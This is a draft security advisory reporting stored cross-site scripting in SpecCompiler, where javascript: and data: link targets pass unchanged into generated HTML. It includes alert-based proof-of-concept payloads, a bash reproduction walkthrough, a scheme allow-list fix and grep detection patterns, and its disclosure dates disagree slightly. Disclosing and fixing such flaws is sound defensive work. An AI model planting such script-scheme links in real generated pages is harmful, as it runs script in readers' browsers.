# Security Advisory — `javascript:`/`data:` URI injection preserved in generated links in SpecCompiler

![CWE-79](https://img.shields.io/badge/CWE--79-555555?style=flat-square) ![XSS](https://img.shields.io/badge/XSS-green?style=flat-square) ![Severity Low](https://img.shields.io/badge/SEVERITY-Low-green?style=flat-square&labelColor=555555) ![Status Reported](https://img.shields.io/badge/STATUS-Reported%2012--19--2026-blue?style=flat-square)

> **Publication date:** 12/19/2026
> **Last updated:** 12/19/2026
> **Severity:** Low
> **CVSS:** 4.3 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N`
> **CWE:** CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')
> **Status:** Draft — reported to the maintainer on 12/19/2026 (awaiting response); CVE request in progress at VulDB
> **Affected versions:** v0.7 and earlier
> **Vendor Resolved new version:** [to be confirmed]

---

## 1. Executive summary

SpecCompiler preserves link targets from the untrusted Markdown document. The HTML filter's link handling only rewrites the `.ext` placeholder to `.html`; it does not validate the URL scheme. The relation-link rewriter likewise only rewrites `@`/`#` selectors. As a result, a Markdown link whose target uses the `javascript:` (or `data:`) scheme survives into the generated HTML and executes when a reader clicks it. This is a script-injection vector in the generated web app, requiring the victim to activate the link.

## 2. Affected products

- **Product:** SpecCompiler (SpecIR)
- **Analyzed version:** commit `5a3129f04436922bed55624963f3fdf6e1f86afa` (main, 2026-10-21)
- **Affected versions:** **v0.7 and earlier.** The same `filters/html.lua` / `relation_link_rewriter.lua` code is present in v0.7.
- **Vendor repository:** https://github.com/SpecIR/SpecCompiler
- **Component:** `models/default/filters/html.lua` (link handling), `src/pipeline/transform/relation_link_rewriter.lua`
- **Access vector:** network — the generated HTML/web app is served to and opened by a victim; the payload is embedded at build time from an untrusted document
- **Unaffected:** not assessed

## 3. Vulnerability description

The HTML filter processes links via `replace_ext_placeholder`, which only replaces `.ext#` → `.html#` and `.ext$` → `.html` in the link target, leaving the scheme untouched. The relation-link rewriter only reacts to targets beginning with `@` or `#` and otherwise leaves the link unchanged. Neither path rejects `javascript:` or `data:` schemes. A document such as `[x](javascript:alert(document.domain))` therefore produces `<a href="javascript:alert(document.domain)">` in the generated output, executing script when the reader activates the link.

This is part of the same "generated HTML is not neutralized" family as advisories `06` (caption), `07` (label/anchor), `08` (raw HTML) and `11` (section id), but it is triggered by a **click** rather than on page load. For a CNA submission it is a good candidate to be listed as an additional vector of a consolidated "stored XSS in generated HTML output" report rather than a separate ID.

> Browser note on the `data:` variant: modern browsers (current Firefox/Chrome) block **top-level navigation** to `data:` URLs from a link click, so the `data:text/html,...` link may not execute in an up-to-date browser, while the `javascript:` link does. The reliable, demonstrated vector is `javascript:` (see the screenshots). Keep `data:` in the advisory as an additional disallowed scheme to reject, not as the primary PoC.

### Required conditions

- **Authentication:** none for the victim viewing the generated site.
- **Privilege:** none.
- **Access vector:** network — the generated web app/page is opened by the victim.
- **User interaction:** required — the victim must click the crafted link.
- **Configuration:** an HTML output (default) generated from an untrusted document containing a link with a `javascript:` or `data:` scheme.

## 4. Impact

### Impact on confidentiality

None directly; the impact is code execution in the victim's browser context upon click.

### Impact on integrity

Low. Script runs in the context of the generated page after the victim activates the link.

### Impact on availability

None directly.

## 5. Classification

### CVSS

- **CVSS 3.1:** 4.3 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N`
  - `AV:N` — the generated page is viewed in a browser over the network.
  - `AC:L` — a crafted link is sufficient.
  - `PR:N` — no privileges.
  - `UI:R` — the victim must click the link.
  - `S:U` — the impact stays within the generated page's scope.
  - `C:N/I:L/A:N` — limited integrity impact, no direct confidentiality or availability impact.
- **CVSS 4.0:** to be confirmed.

### CWE

- CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')

### CAPEC

- CAPEC-592 — Stored XSS

## 6. Exploitation scenario

1. The attacker prepares a Markdown document containing a link with a `javascript:` target, for example `[click](javascript:alert(document.domain))`.
2. The document is included in a project that generates an HTML output.
3. The victim builds the project; the link passes through unchanged into the generated page.
4. The victim (or any reader) clicks the link.
5. The script executes in the reader's browser.

## 7. Technical evidence

### Affected component (file:line)

- `models/default/filters/html.lua:527-529` (`Link` handler → `replace_ext_placeholder`).
- `models/default/filters/html.lua:318-324` (`replace_ext_placeholder`) — only `.ext` rewriting, no scheme validation.
- `src/pipeline/transform/relation_link_rewriter.lua:47-75` — only `@`/`#` selectors handled.

### Vulnerable code

`models/default/filters/html.lua:527-529` at commit `5a3129f0`:

```lua
    Link = function(link)
        return replace_ext_placeholder(link)
    end,
```

`models/default/filters/html.lua:318-324`:

```lua
local function replace_ext_placeholder(link)
    if link.target then
        link.target = link.target:gsub("%.ext#", ".html#")
        link.target = link.target:gsub("%.ext$", ".html")
    end
    return link
end
```

`src/pipeline/transform/relation_link_rewriter.lua:47-75` (excerpt):

```lua
                local link_filter = {
                    Link = function(link)
                        local target = link.target or ""
                        local content_text = pandoc.utils.stringify(link.content)

                        if target:match("^[@#]") then
                            -- Look up by (source id, selector, target_text)
                            local resolved = relation_lookup.find(lookup, row[source_id_field], target, content_text)
                            ...
                        end

                        return link
                    end
                }
```

Attacker-controlled Markdown:

```markdown
Clique aqui: [link](javascript:alert('Poc-San'))

Imagem: [x](data:text/html,<script>alert('Poc-San-data')</script>)
```

### Observed result

The generated HTML preserves the scheme (the `&#39;` is only Pandoc escaping the quote; the `javascript:` scheme is intact and executes on click):

```text
179:<p>Clique aqui: <a href="javascript:alert(&#39;Poc-San&#39;)"
184:href="data:text/html,&lt;script&gt;alert(&#39;Poc-San-data&#39;)&lt;/script&gt;"
index.html tem 'javascript:': 2
```

A packaged runner (`poc.sh`) reproduces the flow.

### Screenshots

The screenshots below are produced by the manual walkthrough in section 8 (see the step mapping there).

<table>
  <tr>
    <td><img src="images/poc-09-js-uri-source.png" alt="javascript: link in source Markdown and preserved in generated HTML" width="320"></td>
    <td><img src="images/poc-09-js-uri-output.png" alt="javascript: link executing on click in the browser (manual open)" width="320"></td>
    <td><img src="images/poc-09-js-uri-output-script.png" alt="javascript: link executing on click when opened by the packaged poc.sh runner" width="320"></td>
  </tr>
  <tr>
    <td align="center"><code>javascript:</code> target preserved in the generated link (steps 1–3)</td>
    <td align="center">Script executes on click (step 4, manual)</td>
    <td align="center">Same execution via the packaged <code>poc.sh</code> run (step 4, script)</td>
  </tr>
</table>

## 8. Proof of concept — manual walkthrough

This section is written to be executed **by hand**, one step at a time, so each step can be captured in a screenshot. Run everything in an isolated test machine or container.

> Before you start: this is a Linux/macOS `bash` walkthrough. Copy the commands exactly. After each step there is an **Expected result** block — that is the moment to take the corresponding screenshot.

**Screenshot map**

| Screenshot file | Produced by |
|---|---|
| `images/poc-09-js-uri-source.png` | Steps 1–3 (the `javascript:` link in the source and the preserved `href` in the generated HTML) |
| `images/poc-09-js-uri-output.png` | Step 4 (the browser executing the script after the click, opened manually) |
| `images/poc-09-js-uri-output-script.png` | Step 4 via the packaged `poc.sh` (the runner opens the page; the link executes on click) |

A packaged runner (`poc.sh`) performs all of the steps below (use `NO_OPEN=1` to skip opening the browser).

### Step 0 — Tools and environment

```bash
pandoc --version | head -1

export SPECCOMPILER_HOME="$HOME/SpecCompiler"
export VENDOR="$HOME/specc-vendor"
export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD
```

**Expected result:** the Pandoc version and the commit:
```text
5a3129f04436922bed55624963f3fdf6e1f86afa
```

### Step 1 — Project with a `javascript:` link

```bash
W="$HOME/xss-jsuri-poc"; rm -rf "$W"; mkdir -p "$W/proj"; cd "$W/proj"

cat > project.yaml <<'YAML'
project:
  code: XSS
  name: javascript URI PoC
template: default
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: www/{spec_id}.html
html5:
  standalone: true
YAML

cat > doc.md <<'MD'
# javascript: URI injection

Clique aqui: [link](javascript:alert('Poc-San'))

Imagem: [x](data:text/html,<script>alert('Poc-San-data')</script>)
MD

cat doc.md
```

**Expected result:** `doc.md` with the `javascript:` and `data:` links.

### Step 2 — Run the build

```bash
cd "$W/proj"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null
```

**Expected result (excerpt):**
```text
INFO  Generated html5: build/www/doc.html
INFO  [HTML-POST] Generated web app: build/www/index.html
```

### Step 3 — Evidence: the scheme is preserved

```bash
grep -nE 'href="javascript:|href="data:' build/www/doc.html
echo "index.html tem 'javascript:': $(grep -c "javascript:" build/www/index.html)"
```

**Expected result:**
```text
179:<p>Clique aqui: <a href="javascript:alert(&#39;Poc-San&#39;)"
184:href="data:text/html,&lt;script&gt;alert(&#39;Poc-San-data&#39;)&lt;/script&gt;"
index.html tem 'javascript:': 2
```

> **Screenshot 1 (`images/poc-09-js-uri-source.png`):** the `doc.md` with the `javascript:` link and the preserved `href="javascript:...` in the generated HTML.

### Step 4 — Execute in the browser (click the link)

```bash
firefox "$W/proj/build/www/index.html" &
# or: chromium "$W/proj/build/www/index.html" &
# or serve it: cd "$W/proj/build/www" && python3 -m http.server 8000  (then http://localhost:8000/index.html)
```

Then **click** the link. **Expected result:** the `alert('Poc-San')` fires on click.

> **Screenshot 2 (`images/poc-09-js-uri-output.png`):** the browser showing the `alert('Poc-San')` after the click (opened manually).
>
> **Screenshot 3 (`images/poc-09-js-uri-output-script.png`):** the same `alert` on click when the page is opened by the packaged `poc.sh` runner (the script uses the marker `Poc-San-script`, so the dialog shows `Poc-San-script`).

### Step 5 — Verify the fix (optional)

The fix in section 11 validates the URL scheme against an allow-list:

```bash
lua5.4 - <<'LUA'
local ALLOWED = { http=true, https=true, mailto=true }
local function safe(target)
  if not target or target == "" then return true end
  local t = tostring(target):gsub("^%s+", "")
  if t:match("^[#/]") or t:match("^%.") then return true end
  local scheme = t:match("^([%a][%w+.-]*):")
  if not scheme then return true end
  return ALLOWED[scheme:lower()] == true
end
local cases = {
  {"https://ok", true}, {"doc.html#sec", true}, {"#sec", true}, {"/abs", true}, {"mailto:a@b", true},
  {"javascript:alert(1)", false}, {"data:text/html,<script>alert(1)</script>", false}, {"  JavaScript:alert(1)", false},
}
local p,f=0,0
for _,c in ipairs(cases) do
  local g=safe(c[1]); local ok=(g==c[2]); if ok then p=p+1 else f=f+1 end
  print(string.format('  [%s] %-48s safe=%s', ok and "PASS" or "FAIL", '"'..c[1]..'"', tostring(g)))
end
print(string.format("resultado: PASS=%d FAIL=%d", p, f))
LUA
```

**Expected result:**
```text
  [PASS] "javascript:alert(1)"                            safe=false
  [PASS] "data:text/html,<script>alert(1)</script>"       safe=false
  [PASS] "  JavaScript:alert(1)"                          safe=false
resultado: PASS=8 FAIL=0
```

### Step 6 — Cleanup

```bash
rm -rf "$HOME/xss-jsuri-poc"
```

**Expected result:** no output.

### Notes and limitations

- Execution requires a **click** (unlike the caption/label/raw-HTML vectors which fire on load).
- The `&#39;` seen in the output is Pandoc escaping the quote; the scheme is unaffected.
- Do not run this against systems you do not own or are not authorized to test.

## 9. Reproduction steps (summary)

1. Create a project with a document containing a link with a `javascript:` (or `data:`) target.
2. Run the build (or `poc.sh`).
3. Inspect the generated HTML for the preserved scheme.
4. Click the link and observe execution.

## 10. Mitigation

- Validate and allow-list URL schemes (for example, permit only relative URLs, `http`, `https`, `mailto`, and `#` fragments) before emitting links.
- Rewrite or reject `javascript:` and `data:` targets.
- Apply the same validation in every link-rewriting path (filter and relation rewriter).
- Add regression tests for disallowed schemes.

## 11. Fix

Recommended change: reject disallowed schemes when processing links.

```lua
local ALLOWED_SCHEMES = { ["http"] = true, ["https"] = true, ["mailto"] = true }

local function is_safe_target(target)
    if not target or target == "" then return true end
    local t = tostring(target):gsub("^%s+", "")     -- browsers ignore leading whitespace
    if t:match("^[#/]") or t:match("^%.") then return true end
    local scheme = t:match("^([%a][%w+.-]*):")
    if not scheme then return true end
    return ALLOWED_SCHEMES[scheme:lower()] == true
end

local function replace_ext_placeholder(link)
    if link.target and not is_safe_target(link.target) then
        link.target = "#"
    elseif link.target then
        link.target = link.target:gsub("%.ext#", ".html#")
        link.target = link.target:gsub("%.ext$", ".html")
    end
    return link
end
```

### Implemented change

[to be completed]

## 12. Detection and indicators

- Markdown links whose target uses a non-allow-listed scheme (`javascript:`, `data:`, `vbscript:`).
- Generated HTML containing `href="javascript:` or `href="data:text/html`.

### Example log search

```bash
# Flag disallowed schemes in source links
grep -rnoE '\]\((javascript|data|vbscript):[^)]*\)' --include=*.md . 2>/dev/null
# Flag disallowed schemes in generated output
grep -rnE 'href="(javascript|data|vbscript):' build/www/*.html 2>/dev/null
```

## 13. Disclosure timeline

| Date | Event |
|------|-------|
| 12/19/2026 | Vulnerability identified and reproduced in an isolated lab |
| 12/18/2026 | First notification sent to the maintainer |
| [DD/MM/YYYY] | Acknowledgement received |
| [DD/MM/YYYY] | Vulnerability validated |
| [DD/MM/YYYY] | CVE requested |
| [DD/MM/YYYY] | Fix available |
| [DD/MM/YYYY] | Advisory published |
| 12/19/2026 | Last update |

## 14. Vendor communication

- **Vendor:** SpecCompiler (SpecIR)
- **Channel used:** email
- **Date of first notification:** 12/19/2026
- **Response status:** [to be completed]
- **Vendor position:** [to be completed]

## 15. Credits

The vulnerability was identified and reported by:

| Role | Name |
|------|------|
| Researcher (discovery and report) | Marcus Santos (M4r7vini) |

## 16. References

- CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting'): https://cwe.mitre.org/data/definitions/79.html
- CAPEC-592 — Stored XSS: https://capec.mitre.org/data/definitions/592.html
- Vendor repository: https://github.com/SpecIR/SpecCompiler

## 17. Revision history

| Version | Date | Description |
|---------|------|-------------|
| 1.0 | 12/19/2026 | Initial publication |

## 18. Legal notice

This advisory is published for educational, defensive, and security-improvement purposes.

The information presented was obtained in an authorized environment and disclosed responsibly or in a coordinated manner. The author does not encourage the use of this information for unauthorized access, service disruption, privacy violations, or any illegal activity.

Use of the information in this document is the sole responsibility of the reader.

## 19. Contact

- Email: marcus.vini.gyn@gmail.com
